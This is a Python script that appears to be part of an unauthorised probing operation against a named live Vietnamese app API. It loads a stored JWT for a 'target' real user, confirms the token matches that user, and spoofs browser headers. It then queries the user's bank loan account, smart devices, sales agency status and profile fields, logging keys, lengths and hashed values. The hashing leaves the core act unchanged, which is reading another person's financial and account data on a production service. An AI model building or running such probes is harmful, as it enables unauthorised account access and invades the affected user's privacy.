#!/usr/bin/env python3
# intent 19438 follow-up (reads2b): detail only for the 4 non-empty read hits; no PII values, only counts/keys/sha8
import json, hashlib, re, time, base64, socket, subprocess, os, sys
HOST = 'api-noble-app.sunshinetech.com.vn'
BASE = 'https://' + HOST
UA = 'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36'
STATE = os.environ.get('PROBE_STATE','state_19438b.json')
RESULT = os.environ.get('PROBE_RESULT','ops_noble_realuser_reads2b_result.txt')
T0 = time.time()
N = 0
LINES = []


def p(x):
    s = str(x)
    print(s, flush=True)
    LINES.append(s)
    try:
        open(RESULT, 'a').write(s + '\n')
    except Exception:
        pass


def md5(b):
    return hashlib.md5(b).hexdigest()[:12]


def sha8(v):
    return hashlib.sha256(str(v).encode()).hexdigest()[:8]


def b64d(s):
    s = s + '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def resolve_edge():
    try:
        inf = socket.getaddrinfo(HOST, 443, proto=socket.IPPROTO_TCP)
        return inf[0][4][0] if inf else None
    except Exception:
        return None


def curl_get(path, tok, ip):
    global N
    cmd = ['curl', '-sS', '--max-time', '25', '--connect-timeout', '10', '-o', '/tmp/_pb',
           '-w', '%{http_code}', '-X', 'GET', '-A', UA,
           '-H', 'Accept: application/json, text/plain, */*',
           '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
           '-H', 'Referer: https://app.noble.vn/', '-H', 'Origin: https://app.noble.vn',
           '-H', 'Authorization: Bearer ' + tok]
    if ip:
        cmd += ['--resolve', '%s:443:%s' % (HOST, ip)]
    cmd += [BASE + path]
    N += 1
    r = subprocess.run(cmd, capture_output=True, text=True)
    bb = b''
    try: bb = open('/tmp/_pb', 'rb').read()
    except Exception: pass
    return (r.stdout or '').strip(), bb


def main():
    S = json.load(open(STATE))
    tok = S['user_jwt_raw']
    m = re.search(r'eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+', tok)
    if m: tok = m.group(0)
    try:
        cl = json.loads(b64d(tok.split('.')[1]))
        p('UJWT sub_match=%s pref_match=%s exp_rem=%s' % (cl.get('sub') == S['target']['id'],
          cl.get('preferred_username') == S['target']['username'], int(cl.get('exp') or 0) - int(time.time())))
    except Exception:
        p('UJWT_DECODE_ERR')
    ip = resolve_edge()
    p('EDGE=' + str(ip))
    out = {}

    # 1) GetSmartDevices detail
    st, bb = curl_get('/api/v1/login/GetSmartDevices', tok, ip)
    d = {}
    try:
        j = json.loads(bb.decode('utf-8', 'replace'))
        dat = j.get('data') or {}
        if isinstance(dat, dict):
            for k in ('first', 'last', 'pageNumber', 'pageSize', 'totalElements', 'totalPages'):
                if k in dat:
                    d[k] = dat.get(k)
            c = dat.get('content')
            d['content_len'] = len(c) if isinstance(c, list) else None
            if isinstance(c, list) and c:
                d['content_keys'] = sorted([k for k in c[0].keys()])[:20] if isinstance(c[0], dict) else None
                # record per-key sha8/len only
                kk = {}
                for k, v in list(c[0].items())[:20]:
                    if isinstance(v, (int, float, bool)) or v is None:
                        kk[k] = v
                    else:
                        kk[k] = {'t': type(v).__name__, 'len': len(str(v)), 'sha8': sha8(v)}
                d['content_first'] = kk
    except Exception as e:
        d['err'] = str(e)[:100]
    out['GetSmartDevices'] = d
    p('SMARTDEVICES http=%s len=%d md5=%s detail=%s' % (st, len(bb), md5(bb), json.dumps(d, ensure_ascii=False)[:800]))
    time.sleep(2)

    # 2) GetBankLoanAccount detail
    st, bb = curl_get('/api/v1/bankloan/GetBankLoanAccount', tok, ip)
    d = {}
    try:
        j = json.loads(bb.decode('utf-8', 'replace'))
        dat = j.get('data')
        if isinstance(dat, list):
            d['rows'] = len(dat)
            if dat and isinstance(dat[0], dict):
                kk = {}
                for k, v in list(dat[0].items())[:30]:
                    if isinstance(v, (int, float, bool)) or v is None:
                        kk[k] = v
                    else:
                        kk[k] = {'t': type(v).__name__, 'len': len(str(v)), 'sha8': sha8(v)}
                d['row0'] = kk
    except Exception as e:
        d['err'] = str(e)[:100]
    out['GetBankLoanAccount'] = d
    p('BANKLOAN http=%s len=%d md5=%s detail=%s' % (st, len(bb), md5(bb), json.dumps(d, ensure_ascii=False)[:800]))
    time.sleep(2)

    # 3) GetSalerAgencyStatus detail
    st, bb = curl_get('/api/v1/saler/GetSalerAgencyStatus', tok, ip)
    d = {}
    try:
        j = json.loads(bb.decode('utf-8', 'replace'))
        dat = j.get('data')
        if isinstance(dat, list):
            d['rows'] = len(dat)
            rows = []
            for r in dat[:6]:
                if isinstance(r, dict):
                    q = {}
                    for k, v in r.items():
                        if isinstance(v, (int, float, bool)) or v is None:
                            q[k] = v
                        else:
                            q[k] = {'len': len(str(v)), 'sha8': sha8(v)}
                    rows.append(q)
            d['rows_sample'] = rows
    except Exception as e:
        d['err'] = str(e)[:100]
    out['GetSalerAgencyStatus'] = d
    p('SALERAGENCY http=%s len=%d md5=%s detail=%s' % (st, len(bb), md5(bb), json.dumps(d, ensure_ascii=False)[:800]))
    time.sleep(2)

    # 4) GetProfileFields field names only
    st, bb = curl_get('/api/v1/login/GetProfileFields', tok, ip)
    d = {}
    try:
        j = json.loads(bb.decode('utf-8', 'replace'))
        dat = j.get('data')
        if isinstance(dat, list):
            d['rows'] = len(dat)
            names = []
            for r in dat[:40]:
                if isinstance(r, dict):
                    nm = r.get('field_name') or r.get('columnObject') or ''
                    if nm:
                        names.append(str(nm))
            d['field_names'] = names[:40]
            d['first_keys'] = sorted(dat[0].keys())[:16] if dat and isinstance(dat[0], dict) else None
    except Exception as e:
        d['err'] = str(e)[:100]
    out['GetProfileFields'] = d
    p('PROFILEFIELDS http=%s len=%d md5=%s detail=%s' % (st, len(bb), md5(bb), json.dumps(d, ensure_ascii=False)[:1000]))
    S['detail2'] = out
    S['detail_done'] = True
    json.dump(S, open(STATE, 'w'), ensure_ascii=False)
    p('=== COMPLETE probes=%d elapsed=%ds ===' % (N, int(time.time() - T0)))


if __name__ == '__main__':
    main()
